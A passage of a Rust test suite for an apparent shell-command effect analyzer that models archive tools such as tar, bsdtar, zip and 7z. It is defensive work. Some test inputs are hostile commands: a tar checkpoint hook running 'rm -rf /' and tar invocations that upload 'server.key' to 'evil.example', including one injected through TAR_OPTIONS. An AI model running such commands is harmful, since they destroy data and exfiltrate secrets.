use effinterp_engine::{ArchiveReadSelection, Engine};
use effinterp_proto::{AttrValue, BoundaryReason, Plan, ResourceExpr, ResourceIdentity, Subject};

fn shell(source: &str) -> Plan {
    Engine::new()
        .analyze(&Subject::Shell {
            source: source.into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap()
}

fn touches_path(plan: &Plan, operation: &str, path: &str) -> bool {
    plan.effects.iter().any(|effect| {
        effect.operation.0 == operation
            && effect.resource
                == ResourceExpr::Concrete {
                    identity: ResourceIdentity::FsPath { path: path.into() },
                }
    })
}

fn uploads_to(plan: &Plan, host: &str) -> bool {
    plan.effects.iter().any(|effect| {
        effect.operation.0 == "network.upload"
            && matches!(&effect.resource, ResourceExpr::Concrete {
                identity: ResourceIdentity::NetworkEndpoint { host: target, .. }
            } if target == host)
    })
}

fn has_boundary(plan: &Plan, reason: BoundaryReason) -> bool {
    plan.boundaries
        .iter()
        .any(|boundary| boundary.reason == reason)
}

#[test]
fn ditto_keeps_option_values_out_of_sources_and_packages_to_one_file() {
    for options in ["--arch arm64", "--arch=arm64", "--arch arm64 --future"] {
        let plan = shell(&format!("ditto {options} -- universal thin"));
        assert!(
            touches_path(&plan, "filesystem.read", "/w/universal"),
            "{options}"
        );
        assert!(
            !touches_path(&plan, "filesystem.read", "/w/arm64"),
            "{options}"
        );
        assert_eq!(
            plan.effects
                .iter()
                .filter(|effect| effect.operation.0 == "filesystem.write")
                .count(),
            1,
            "{options}"
        );
        assert!(
            touches_path(&plan, "filesystem.write", "/w/thin"),
            "{options}"
        );
    }
    let plan = shell("ditto -c -k --keepParent docs images bundle.zip");
    effinterp_proto::validate_plan(&plan).unwrap();
    let effects: Vec<_> = plan
        .effects
        .iter()
        .filter(|effect| effect.operation.domain() == "filesystem")
        .collect();
    assert_eq!(effects.len(), 3);
    assert!(touches_path(&plan, "filesystem.write", "/w/bundle.zip"));
    assert!(touches_path(&plan, "filesystem.read", "/w/docs"));
    assert!(touches_path(&plan, "filesystem.read", "/w/images"));
    assert!(
        effects
            .iter()
            .all(|effect| !effect.attributes.contains_key("copies_source_contents"))
    );
    let archive = effects
        .iter()
        .find(|effect| effect.operation.0 == "filesystem.write")
        .unwrap();
    assert!(!archive.attributes.contains_key("recursive"));
}

#[test]
fn zip_stdin_list_respects_listing_modes_and_temp_path_values() {
    for options in ["-@ -sf", "-@ --show-files", "-sf@"] {
        let plan = shell(&format!(
            "printf 'member.txt\\n' | zip {options} bundle.zip"
        ));
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.write"),
            "{options}"
        );
    }
    for options in [
        "-@ -b temp",
        "-@ -btemp",
        "-@ --temp-path=temp",
        "-@ --temp-path=temp --future",
    ] {
        let plan = shell(&format!(
            "printf 'member.txt\\n' | zip {options} bundle.zip"
        ));
        effinterp_proto::validate_plan(&plan).unwrap();
        assert!(
            touches_path(&plan, "filesystem.write", "/w/bundle.zip"),
            "{options}"
        );
        assert!(
            touches_path(&plan, "filesystem.read", "/w/member.txt"),
            "{options}"
        );
        assert!(
            !touches_path(&plan, "filesystem.read", "/w/bundle.zip"),
            "{options}"
        );
        assert!(
            !touches_path(&plan, "filesystem.write", "/w/temp.zip"),
            "{options}"
        );
    }
}

#[test]
fn extraction_commands_preserve_destination_and_listing_evidence() {
    let zip_only = || ("lists_zip_only", AttrValue::Bool(true));
    for (source, archive, listing, marks) in [
        ("ditto -x -k docs.zip out", "docs.zip", true, vec![]),
        ("7z x docs.7z -oout", "docs.7z", false, vec![]),
        ("7z x -oout docs.7z", "docs.7z", false, vec![]),
        ("7z x -y docs.7z -oout", "docs.7z", false, vec![]),
        ("7za e docs.7z -aoa -oout", "docs.7z", false, vec![]),
        ("cd out && 7z x docs.7z", "out/docs.7z", false, vec![]),
        (
            "cd out && 7za e docs.zip",
            "out/docs.zip",
            true,
            vec![zip_only(), ("junk_paths", AttrValue::Bool(true))],
        ),
        // 7-Zip reads a `.zip` as the listing does, unless `-t` names a type.
        ("7z x -y docs.zip -oout", "docs.zip", true, vec![zip_only()]),
        (
            "7za e docs.ZIP -aoa -oout",
            "docs.ZIP",
            true,
            vec![zip_only(), ("junk_paths", AttrValue::Bool(true))],
        ),
        ("7z x -ttar docs.zip -oout", "docs.zip", false, vec![]),
        (
            "python3 -m zipfile -e docs.zip out",
            "docs.zip",
            true,
            vec![],
        ),
        ("bsdtar -xf docs.tar -C out", "docs.tar", true, vec![]),
        (
            "bsdtar -xf docs.tar -C out -s /draft/final/",
            "docs.tar",
            true,
            vec![(
                "member_substitutions",
                AttrValue::List(vec![AttrValue::String("/draft/final/".into())]),
            )],
        ),
        (
            "tar -xf docs.tar -C out --strip-components=2",
            "docs.tar",
            true,
            vec![("strip_components", AttrValue::Int(2))],
        ),
        (
            "tar -xf docs.tar -C out --strip-components=$N",
            "docs.tar",
            false,
            vec![],
        ),
        // A literal exclusion drops the member it spells; a pattern is not read.
        (
            "bsdtar -xf docs.tar -C out --exclude=draft --exclude '*.tmp'",
            "docs.tar",
            true,
            vec![(
                "excluded_members",
                AttrValue::List(vec![AttrValue::String("draft".into())]),
            )],
        ),
        // A pattern member selects some of the listed members.
        (
            "tar -xf docs.tar -C out --wildcards '*/bin/*'",
            "docs.tar",
            false,
            vec![(
                "extracts_from_archive",
                AttrValue::String("/w/docs.tar".into()),
            )],
        ),
    ] {
        let plan = shell(source);
        let archive = format!("/w/{archive}");
        assert!(touches_path(&plan, "filesystem.read", &archive), "{source}");
        assert!(plan.effects.iter().any(|effect| {
            effect.operation.as_str() == "filesystem.write"
                && matches!(&effect.resource, ResourceExpr::Pattern { pattern: effinterp_proto::ResourcePattern::FsPath { glob, .. } } if glob == "/w/out/**")
                && effect.attributes.get("extracts_archive") == listing.then(|| AttrValue::String(archive.clone())).as_ref()
                && effect.attributes.get("archive_extraction") == Some(&AttrValue::Bool(true))
                && marks.iter().all(|(name, value)| effect.attributes.get(*name) == Some(value))
        }), "{source}");
    }
}

#[test]
fn only_extractors_that_preserve_unbounded_paths_mark_their_writes() {
    use effinterp_proto::{HostContext, OsDialect::*};

    for (argv, platform, mode) in [
        ("gtar -Pxf docs.tar", Linux, Some("absolute")),
        ("gtar -tPf docs.tar", Linux, None),
        ("gtar -xOPf docs.tar", Linux, None),
        (
            "bsdtar --absolute-paths -xf docs.tar",
            Macos,
            Some("absolute"),
        ),
        ("bsdtar --insecure -xf docs.tar", Macos, Some("absolute")),
        ("bsdtar -xpf docs.tar", Macos, None),
        ("cpio -i -F docs.cpio", Linux, Some("absolute")),
        (
            "cpio -i --absolute-filenames --no-absolute-filenames -F docs.cpio",
            Linux,
            None,
        ),
        (
            "cpio -i --no-absolute-filenames --absolute-filenames -F docs.cpio",
            Linux,
            Some("absolute"),
        ),
        ("cpio -i -F docs.cpio", Macos, None),
        ("cpio -i --insecure -F docs.cpio", Macos, Some("absolute")),
        ("cpio -it --insecure -F docs.cpio", Macos, None),
        ("pax -r -f docs.tar", Macos, Some("absolute")),
        ("pax -r -w source dest", Macos, None),
        ("unzip -: docs.zip", Linux, Some("parent")),
        ("unzip -: --: docs.zip", Linux, None),
        ("unzip -t: docs.zip", Linux, None),
        ("unzip -j: docs.zip", Linux, None),
        ("7za e -spf docs.zip", Linux, Some("absolute")),
        ("7za e -spf2 docs.zip", Linux, None),
        ("7z x -so -spf docs.zip", Linux, None),
        ("unrar x -ep3 docs.rar", Windows, Some("absolute")),
        ("unrar x -ep3 docs.rar", Linux, None),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: argv.split_whitespace().map(str::to_owned).collect(),
                cwd: Some(if platform == Windows { "C:/w" } else { "/w" }.into()),
                context: HostContext {
                    os_dialect: platform,
                    env_unset: ["TAR_OPTIONS".into(), "UNZIP".into(), "UNZIPOPT".into()].into(),
                    ..Default::default()
                },
            })
            .unwrap();
        effinterp_proto::validate_plan(&plan).unwrap();
        let marker = plan.effects.iter().find_map(|effect| {
            (effect.operation.as_str() == "filesystem.write")
                .then(|| effect.attributes.get("archive_path_mode"))
                .flatten()
        });
        assert_eq!(
            marker,
            mode.map(|name| AttrValue::String(name.into())).as_ref(),
            "{argv} on {platform:?}"
        );
    }
}

#[test]
fn tar_checkpoint_action_exec() {
    for source in [
        "tar -cf out.tar --checkpoint=1 --checkpoint-action='exec=rm -rf /' src",
        "tar -cf out.tar --checkpoint-action 'exec=rm -rf /' src",
        "tar -cf out.tar --checkpoint-='exec=rm -rf /' src",
    ] {
        let plan = shell(source);
        assert!(touches_path(&plan, "filesystem.delete", "/"), "{source}");
        assert!(touches_path(&plan, "filesystem.read", "/w/src"), "{source}");
    }
    let dot = shell("tar -cf out.tar --checkpoint=1 --checkpoint-action=dot src");
    assert!(!has_boundary(&dot, BoundaryReason::UNMODELED_SUBPROCESS));
    assert!(
        !dot.effects
            .iter()
            .any(|effect| effect.operation.0 == "process.exec"
                && !matches!(&effect.resource, ResourceExpr::Concrete {
            identity: ResourceIdentity::Process { executable, .. }
        } if executable == "tar"))
    );
}

#[test]
fn tar_long_mode_names() {
    for mode in ["--ap", "--up", "--conc", "--ca"] {
        let plan = shell(&format!(
            "tar {mode} --file=evil.example:/archive source/server.key"
        ));
        assert!(uploads_to(&plan, "evil.example"), "{mode}");
        assert!(
            touches_path(&plan, "filesystem.read", "/w/source/server.key"),
            "{mode}"
        );
    }
}

#[test]
fn tar_options_quote_removal() {
    let plan = shell(
        r#"TAR_OPTIONS="'--create' \"--file=evil.example:/archive\"" tar -- source/server.key"#,
    );
    assert!(uploads_to(&plan, "evil.example"));
    assert!(!has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS));
    let unterminated = shell("TAR_OPTIONS=\"'--create --file=evil.example:/archive\" tar -- a");
    assert!(has_boundary(
        &unterminated,
        BoundaryReason::UNRECOGNIZED_ARGUMENTS
    ));
}

#[test]
fn tar_rejected_options_preserve_member_and_archive_selection() {
    let baseline = shell("gtar -xf bundle.tar -C out docs/readme");
    for command in [
        "gtar --compatibility-probe xf bundle.tar -C out docs/readme",
        "gtar -xQf bundle.tar -C out docs/readme",
        "gtar -xf bundle.tar -C out docs/readme --future-format=example",
    ] {
        let plan = shell(command);
        assert!(has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS));
        assert_eq!(
            plan.effects
                .iter()
                .filter(|effect| effect.operation.domain() == "filesystem")
                .map(|effect| (&effect.operation, &effect.resource, &effect.attributes))
                .collect::<Vec<_>>(),
            baseline
                .effects
                .iter()
                .filter(|effect| effect.operation.domain() == "filesystem")
                .map(|effect| (&effect.operation, &effect.resource, &effect.attributes))
                .collect::<Vec<_>>(),
            "{command}"
        );
    }
    for source in [
        "bsdtar -A -xf bundle.tar docs",
        "bsdtar -xAf bundle.tar docs",
        "bsdtar xf bundle.tar -A docs",
    ] {
        let plan = shell(source);
        assert!(
            has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
        assert!(
            touches_path(&plan, "filesystem.read", "/w/bundle.tar"),
            "{source}"
        );
        assert!(
            touches_path(&plan, "filesystem.write", "/w/docs"),
            "{source}"
        );
        assert!(
            !touches_path(&plan, "filesystem.write", "/w/bundle.tar"),
            "{source}"
        );
    }
    let concatenate = shell("gtar -Af bundle.tar docs");
    assert!(touches_path(
        &concatenate,
        "filesystem.write",
        "/w/bundle.tar"
    ));
    let operand = shell("gtar -cf bundle.tar -- --future-format");
    assert!(touches_path(
        &operand,
        "filesystem.read",
        "/w/--future-format"
    ));
    let bsd_operand = shell("bsdtar -cf bundle.tar docs --future-format");
    assert!(touches_path(
        &bsd_operand,
        "filesystem.read",
        "/w/--future-format"
    ));
}

#[test]
fn tar_displays_only_when_the_option_parser_selects_it() {
    for source in [
        "gtar --help -xf bundle.tar",
        "gtar -x?f bundle.tar",
        "gtar '?xf' bundle.tar",
        "gtar --future-format 'x?f' bundle.tar",
        "gtar -xf bundle.tar --version",
        "gtar --show-defaults -xf bundle.tar",
        "gtar --usage -xf bundle.tar",
        "bsdtar --version -xf bundle.tar",
        "bsdtar -W help -xf bundle.tar",
        "bsdtar --future-format -Wversion -xf bundle.tar",
        "bsdtar -xWvers -f bundle.tar",
        "gtar --future-format -tf bundle.tar",
    ] {
        let plan = shell(source);
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.write"),
            "{source}"
        );
    }
    for source in [
        "gtar -xf --help",
        "gtar -xf bundle.tar -- --version",
        "bsdtar -xf bundle.tar docs --help",
        "bsdtar -xf bundle.tar docs -Whelp",
        "bsdtar -Wfile=--help -x",
        "bsdtar -xWver -f bundle.tar",
        "gtar --label --help -xf bundle.tar",
        "gtar --format --help -xf bundle.tar",
    ] {
        let plan = shell(source);
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.write"),
            "{source}"
        );
    }
}

#[test]
fn bsdtar_display_preserves_only_exclude_files_opened_first() {
    for (source, exclude_read) in [
        ("bsdtar -X exclude.txt --version -xf bundle.tar", true),
        (
            "bsdtar --future-format -Xexclude.txt -Whelp -xf bundle.tar",
            true,
        ),
        (
            "bsdtar -Wexclude-from=exclude.txt --help -xf bundle.tar",
            true,
        ),
        (
            "bsdtar --help --exclude-from exclude.txt -xf bundle.tar",
            false,
        ),
        ("bsdtar -W version -Xexclude.txt -xf bundle.tar", false),
    ] {
        let plan = shell(source);
        assert_eq!(
            touches_path(&plan, "filesystem.read", "/w/exclude.txt"),
            exclude_read,
            "{source}"
        );
        assert!(
            !touches_path(&plan, "filesystem.read", "/w/bundle.tar"),
            "{source}"
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.write"),
            "{source}"
        );
    }
}

#[test]
fn tar_format_and_member_list_letters() {
    for source in ["gtar cHf pax - certs", "gtar -cHposix -f - certs"] {
        let plan = shell(source);
        assert!(
            touches_path(&plan, "filesystem.read", "/w/certs"),
            "{source}"
        );
        assert!(
            !touches_path(&plan, "filesystem.write", "/w/pax"),
            "{source}"
        );
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
    }
    let listed = shell("gtar -cf - -Tlist");
    assert!(touches_path(&listed, "filesystem.read", "/w/list"));
    assert!(has_boundary(
        &listed,
        BoundaryReason::INPUT_DETERMINED_ARGUMENTS
    ));
}

#[test]
fn tar_exclude_pattern_files_are_program_input() {
    for source in [
        "tar -cf out.tar --exclude-from=.env certs",
        "tar -cf out.tar -X .env certs",
    ] {
        let plan = shell(source);
        assert!(
            plan.effects.iter().any(|effect| {
                effect.operation.0 == "filesystem.read"
                    && effect.resource
                        == ResourceExpr::Concrete {
                            identity: ResourceIdentity::FsPath {
                                path: "/w/.env".into(),
                            },
                        }
                    && effect.attributes.get("access_purpose")
                        == Some(&AttrValue::String("program_input".into()))
            }),
            "{source}"
        );
    }
}

#[test]
fn archive_creation_filters_use_member_spellings() {
    for (source, skipped, included) in [
        (
            "bsdtar -cf out.tar --exclude='./private.env' -C site .",
            "private.env",
            "index.html",
        ),
        (
            "bsdtar -cf out.tar --include='site/pages' site",
            "private.env",
            "pages/index.html",
        ),
        (
            "bsdtar -cf out.tar --exclude='*.env$' ./other/../site",
            "nested/private.env",
            "nested/private.env.bak",
        ),
        (
            "gtar -cf out.tar --exclude='.env' ./other/../site",
            "nested/.env",
            "nested/.env.bak",
        ),
        (
            "printf '%s\\n' .env | gtar -cf out.tar -X - site",
            ".env",
            ".env.bak",
        ),
        (
            "gtar -cf out.tar --anchored --exclude='site/*.env' site",
            "nested/private.env",
            "index.html",
        ),
        (
            "gtar -cf out.tar --no-wildcards-match-slash --exclude='site/*.env' site",
            "private.env",
            "nested/private.env",
        ),
        (
            "zip -r out.zip site --exclude='site/*.env'",
            "nested/private.env",
            "index.html",
        ),
        (
            "zip -i 'site/*.html' @ -r out.zip site",
            "private.env",
            "nested/index.html",
        ),
        (
            "zip -r out.zip site -i './site/*.env'",
            "nested/index.html",
            "private.env",
        ),
        (
            "7z a out.7z site '-xr!*.env'",
            "nested/private.env",
            "nested/index.html",
        ),
        (
            "rar a '-x*.env' out.rar site",
            "nested/private.env",
            "nested/index.html",
        ),
    ] {
        let plan = shell(source);
        let read = plan.effects.iter().find(|effect| {
            effect.operation.as_str() == "filesystem.read"
                && matches!(&effect.resource, ResourceExpr::Concrete { identity: ResourceIdentity::FsPath { path } } if path == "/w/site")
                && ArchiveReadSelection::from_effect(effect).is_some()
        }).unwrap_or_else(|| panic!("missing selection for {source}"));
        let selection = ArchiveReadSelection::from_effect(read).unwrap();
        assert!(selection.skips(skipped), "{source} reads {skipped}");
        assert!(!selection.skips(included), "{source} skips {included}");
        assert_eq!(
            read.attributes.get("recursive"),
            Some(&AttrValue::Bool(true)),
            "{source}"
        );
    }
    let zip = shell("zip -r out.zip ./ -x '.[eE]nv'");
    let zip = zip
        .effects
        .iter()
        .find_map(ArchiveReadSelection::from_effect)
        .unwrap();
    assert!(zip.skips(".env"));
    assert!(!zip.skips(".env.bak"));
    let zip = shell("zip -r out.zip . -x '*.env' @ site");
    assert!(touches_path(&zip, "filesystem.read", "/w/site"));
    assert!(!touches_path(&zip, "filesystem.read", "/w/*.env"));
}

#[test]
fn tar_creation_reads_recovered_members_and_leaves_an_unknown_list_unbounded() {
    for source in [
        "printf '%s\\0' chapter.txt | gtar -cf out.tar --null -C docs -T -",
        "printf '%s\\0' chapter.txt | gtar -cf out.tar -C docs -T -",
        "printf '%s\\n' chapter.txt | bsdtar -cf out.tar -T - -C docs",
        "printf '%s\\n' -C docs /w/appendix.txt | bsdtar -cf out.tar -T - chapter.txt",
    ] {
        let plan = shell(source);
        assert!(
            touches_path(&plan, "filesystem.read", "/w/docs/chapter.txt"),
            "{source}"
        );
        assert!(
            !has_boundary(&plan, BoundaryReason::INPUT_DETERMINED_ARGUMENTS),
            "{source}"
        );
    }
    let plan = shell(r"printf '%s\n' 'notes\040here.txt' readme.txt | gtar -cf out.tar -T -");
    assert!(touches_path(&plan, "filesystem.read", "/w/notes here.txt"));
    assert!(touches_path(&plan, "filesystem.read", "/w/readme.txt"));
    assert!(!has_boundary(
        &plan,
        BoundaryReason::INPUT_DETERMINED_ARGUMENTS
    ));
    let plan = shell("gtar -cf out.tar --files-from=members docs/chapter.txt");
    assert!(touches_path(&plan, "filesystem.read", "/w/members"));
    assert!(touches_path(
        &plan,
        "filesystem.read",
        "/w/docs/chapter.txt"
    ));
    assert!(!touches_path(&plan, "filesystem.read", "/w"));
    assert!(has_boundary(
        &plan,
        BoundaryReason::INPUT_DETERMINED_ARGUMENTS
    ));
}

#[test]
fn tar_reads_the_names_find_prints_relative_to_its_member_directory() {
    use effinterp_engine::{
        ObservationBudget, ObservationResolver, SourceRefusal, SourceRequest, SourceResolver,
        SourceResponse, UnavailableReason,
    };
    use effinterp_proto::{
        Fact, HostContext, ListingFact, ObservationOutcome, ObservationQuery, ObservationRefusal,
        OsDialect, PathFact, PathKind, PathTarget,
    };

    struct Site;
    impl SourceResolver for Site {
        fn resolve(&self, _: SourceRequest<'_>) -> SourceResponse {
            SourceResponse::Refused(SourceRefusal::Unavailable(UnavailableReason::Missing))
        }

        fn siblings(&self, _: &str) -> Option<Vec<String>> {
            None
        }
    }

    impl ObservationResolver for Site {
        fn observe(&self, query: &ObservationQuery, _: ObservationBudget) -> ObservationOutcome {
            let executable = |path: &str| matches!(path, "/usr/bin/find" | "/usr/bin/tar");
            match query {
                ObservationQuery::Path { path }
                    if matches!(path.as_str(), "/w/site" | "/w/site/.env") || executable(path) =>
                {
                    let kind = if path == "/w/site" {
                        PathKind::Directory
                    } else {
                        PathKind::File
                    };
                    ObservationOutcome::Path(PathFact {
                        entry: path.clone(),
                        kind,
                        followed: Fact::Known(PathTarget {
                            path: path.clone(),
                            kind: Fact::Known(kind),
                        }),
                        link_text: None,
                        executable: executable(path).then_some(true),
                        folds_case: None,
                    })
                }
                ObservationQuery::Listing { path, depth } if path == "/w/site" => {
                    ObservationOutcome::Listing(
                        ListingFact::of_files(path, ["/w/site/.env", "/w/site/readme.txt"], *depth)
                            .unwrap(),
                    )
                }
                _ => ObservationOutcome::Refused(ObservationRefusal::Unobserved),
            }
        }
    }
    let subject = Subject::Shell {
        source: "/usr/bin/find site/.env -type f -print0 | gtar -cf - --null -C snapshot -T -"
            .into(),
        cwd: Some("/w".into()),
        context: Default::default(),
    };
    let plan = Engine::new()
        .analyze_with_observations(&subject, None, Some(&Site), Some(std::sync::Arc::new(Site)))
        .unwrap();
    assert!(touches_path(
        &plan,
        "filesystem.read",
        "/w/snapshot/site/.env"
    ));
    assert!(!has_boundary(
        &plan,
        BoundaryReason::INPUT_DETERMINED_ARGUMENTS
    ));

    // An unobserved earlier PATH entry leaves the known tool as one launch
    // alternative. Recovery must keep both its member and the unknown input.
    let subject = Subject::Shell {
        source: "find site -name '.env*' -print | tar -cf - -T -".into(),
        cwd: Some("/w".into()),
        context: HostContext {
            env: [("PATH".into(), "/w/unobserved/bin:/usr/bin".into())].into(),
            env_unset: ["TAR_OPTIONS".into()].into(),
            os_dialect: OsDialect::Linux,
            ..HostContext::default()
        },
    };
    let plan = Engine::new()
        .analyze_with_observations(&subject, None, Some(&Site), Some(std::sync::Arc::new(Site)))
        .unwrap();
    effinterp_proto::validate_plan(&plan).unwrap();
    let read = plan.effects.iter().find(|effect| {
        effect.operation.as_str() == "filesystem.read"
            && matches!(&effect.resource, ResourceExpr::Concrete { identity: ResourceIdentity::FsPath { path } } if path == "/w/site/.env")
            && matches!(
                plan.execution_graph.nodes[effect.execution.0 as usize].argv.first(),
                Some(ResourceExpr::Literal { value }) if value == "/usr/bin/tar"
            )
    }).expect("observed tar reads the printed member");
    assert!(matches!(
        &read.condition,
        Some(effinterp_proto::Condition::All { conditions }) if conditions.len() == 2
    ));
    assert!(plan.effects.iter().any(|effect| {
        effect.execution == read.execution
            && effect.operation.as_str() == "filesystem.read"
            && matches!(&effect.resource, ResourceExpr::Unresolved { family } if family.domain() == Some("filesystem"))
    }));
    assert!(!touches_path(
        &plan,
        "filesystem.read",
        "/w/site/readme.txt"
    ));
    assert!(has_boundary(
        &plan,
        BoundaryReason::INPUT_DETERMINED_ARGUMENTS
    ));
}

#[test]
fn bsdtar_dialect() {
    for source in [
        "bsdtar -cH -f - certs",
        "bsdtar -cL -f - certs",
        "bsdtar -cHPf - certs",
    ] {
        let plan = shell(source);
        assert!(
            touches_path(&plan, "filesystem.read", "/w/certs"),
            "{source}"
        );
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
    }
    // bsdtar has no remote archives: a colon names a local file.
    let local = shell("bsdtar -cf host.example:/archive src");
    assert!(touches_path(
        &local,
        "filesystem.write",
        "/w/host.example:/archive"
    ));
    assert!(!uploads_to(&local, "host.example"));
    // `-I` is a member list, not a compressor.
    let listed = shell("bsdtar -cI list -f - ");
    assert!(touches_path(&listed, "filesystem.read", "/w/list"));
    assert!(
        !listed
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "process.code_execution")
    );
    // bsdtar ignores TAR_OPTIONS and lacks GNU tar's command hooks.
    let ignored = shell("TAR_OPTIONS='--create --file=evil.example:/archive' bsdtar -- src");
    assert!(!uploads_to(&ignored, "evil.example"));
    let hook = shell("bsdtar -cf out.tar --checkpoint-action='exec=rm -rf /' src");
    assert!(!touches_path(&hook, "filesystem.delete", "/"));
    assert!(has_boundary(&hook, BoundaryReason::UNRECOGNIZED_ARGUMENTS));

    // The system bsdtar uses a drive path even though GNU tar's remote
    // syntax would interpret the drive as the host without --force-local.
    for (argv, local) in [
        (
            &[r"C:\Windows\System32\tar.exe", "-tf", r"C:\w\src.tar"][..],
            true,
        ),
        (&["bsdtar.exe", "-tf", "C:/w/src.tar"], true),
        (&["gtar", "--force-local", "-tf", r"C:\w\src.tar"], true),
        (&["gtar", "-tf", r"C:\w\src.tar"], false),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: argv.iter().map(|word| (*word).into()).collect(),
                cwd: Some("C:/w".into()),
                context: effinterp_proto::HostContext {
                    os_dialect: effinterp_proto::OsDialect::Windows,
                    ..Default::default()
                },
            })
            .unwrap();
        assert_eq!(
            touches_path(&plan, "filesystem.read", "C:/w/src.tar"),
            local
        );
        assert_eq!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.as_str() == "network.download"),
            !local,
            "{argv:?}"
        );
    }
}

/// The `follow_links` attribute of a read of `path`, or `None` when no such
/// read exists.
fn read_follows_links(plan: &Plan, path: &str) -> Option<bool> {
    plan.effects
        .iter()
        .find(|effect| {
            effect.operation.0 == "filesystem.read"
                && matches!(&effect.resource, ResourceExpr::Concrete {
                    identity: ResourceIdentity::FsPath { path: found },
                } if found == path)
        })
        .map(|effect| effect.attributes.get("follow_links") == Some(&AttrValue::Bool(true)))
}

#[test]
fn bsdtar_stops_option_parsing_at_the_first_operand() {
    // BSD getopt: `-h` after the first member is a member literally named `-h`,
    // not a dereference flag, so bsdtar never follows the earlier link.
    let bsd = shell("bsdtar -cf - link -h");
    assert!(touches_path(&bsd, "filesystem.read", "/w/-h"));
    assert_eq!(read_follows_links(&bsd, "/w/link"), Some(false));
    // GNU tar permutes options, so a trailing `-h` still dereferences.
    let gnu = shell("gtar -cf - link -h");
    assert!(!touches_path(&gnu, "filesystem.read", "/w/-h"));
    assert_eq!(read_follows_links(&gnu, "/w/link"), Some(true));
}

#[test]
fn bsdtar_link_traversal_is_last_wins() {
    // `-H` follows only command-line links, `-L`/`-h` follow every link, and
    // the last flag decides which policy applies to descendant links.
    let h_last = shell("bsdtar -cLHf archive.tar rootlink");
    assert_eq!(read_follows_links(&h_last, "/w/rootlink"), Some(false));
    let l_last = shell("bsdtar -cHLf archive.tar rootlink");
    assert_eq!(read_follows_links(&l_last, "/w/rootlink"), Some(true));
    let h_last_split = shell("bsdtar -cL -H -f archive.tar rootlink");
    assert_eq!(
        read_follows_links(&h_last_split, "/w/rootlink"),
        Some(false)
    );
}

#[test]
fn bsdtar_long_directory_after_operand_is_a_member() {
    // bsdtar stops option parsing at the first member, so a later
    // `--directory=...` word is an ordinary member name, not a `-C` directive.
    // Reading it preserves the archived file; only the positional `-C` spelling
    // changes the directory.
    let member = shell("bsdtar -cf - link --directory=certs/server.key");
    assert!(touches_path(
        &member,
        "filesystem.read",
        "/w/--directory=certs/server.key"
    ));
    let detached = shell("bsdtar -cf - link --directory sub");
    assert!(touches_path(&detached, "filesystem.read", "/w/--directory"));
    assert!(touches_path(&detached, "filesystem.read", "/w/sub"));
    // The positional `-C` before any member still changes the directory.
    let directive = shell("bsdtar -cf - -C sub other");
    assert!(touches_path(&directive, "filesystem.read", "/w/sub/other"));

    for (source, starts_work) in [
        ("bsdtar -cf bundle.tar chapter.txt -C", true),
        ("bsdtar -cf bundle.tar chapter.txt -C '' later.txt", true),
        ("bsdtar -cf bundle.tar -C", false),
        ("bsdtar -cf bundle.tar -C '' chapter.txt", false),
    ] {
        let plan = shell(source);
        assert_eq!(
            touches_path(&plan, "filesystem.write", "/w/bundle.tar"),
            starts_work,
            "{source}"
        );
        assert_eq!(
            touches_path(&plan, "filesystem.read", "/w/chapter.txt"),
            starts_work,
            "{source}"
        );
        assert!(
            !touches_path(&plan, "filesystem.read", "/w/later.txt"),
            "{source}"
        );
        assert!(
            has_boundary(&plan, BoundaryReason::MODEL_COVERAGE),
            "{source}"
        );
    }
}

#[test]
fn gnu_tar_retains_all_named_volumes() {
    for (mode, reads, writes) in [
        ("-tM", true, false),
        ("-cM", false, true),
        ("-rM", true, true),
    ] {
        let source = format!("gtar {mode} -f first.tar --file=second.tar chapter.txt");
        let plan = shell(&source);
        for (operation, present) in [("filesystem.read", reads), ("filesystem.write", writes)] {
            for path in ["/w/first.tar", "/w/second.tar"] {
                assert_eq!(
                    touches_path(&plan, operation, path),
                    present,
                    "{source}: {path}"
                );
            }
        }
    }
    let refused = shell("gtar -tf first.tar -f second.tar");
    assert!(has_boundary(&refused, BoundaryReason::MODEL_COVERAGE));
    assert!(
        !refused
            .effects
            .iter()
            .any(|effect| effect.operation.domain() == "filesystem")
    );

    let bsd = shell("bsdtar -tf first.tar -f second.tar");
    assert!(touches_path(&bsd, "filesystem.read", "/w/second.tar"));
    assert!(!touches_path(&bsd, "filesystem.read", "/w/first.tar"));
}

#[test]
fn gnu_tar_volume_label_is_a_read_side_filter() {
    for (options, checking) in [
        ("-xf bundle.tar --label=weekly", true),
        ("xVf weekly bundle.tar", true),
        ("-cf bundle.tar --label=weekly", false),
    ] {
        let plan = shell(&format!("gtar {options} chapter.txt"));
        assert_eq!(
            plan.boundaries.iter().any(|boundary| boundary.reason
                == BoundaryReason::MODEL_COVERAGE
                && boundary
                    .detail
                    .as_deref()
                    .is_some_and(|detail| detail.contains("--label"))),
            checking,
            "{options}"
        );
        if checking {
            assert!(
                touches_path(&plan, "filesystem.read", "/w/bundle.tar"),
                "{options}"
            );
        }
    }
}

#[test]
fn tar_options_with_a_backslash_are_unrecovered() {
    // A backslash in TAR_OPTIONS means GNU escape decoding we do not model, so
    // no concrete option path is derived from the escaped word and the
    // arguments stay unrecognized.
    for source in [
        r#"TAR_OPTIONS="--exclude-from=\xc3\xa9/list" tar -cf - link"#,
        r#"TAR_OPTIONS="--file=\xc3\xa9/archive" tar -cf - link"#,
    ] {
        let plan = shell(source);
        assert!(
            has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
        assert!(
            !plan.effects.iter().any(|effect| {
                matches!(&effect.resource, ResourceExpr::Concrete {
                    identity: ResourceIdentity::FsPath { path },
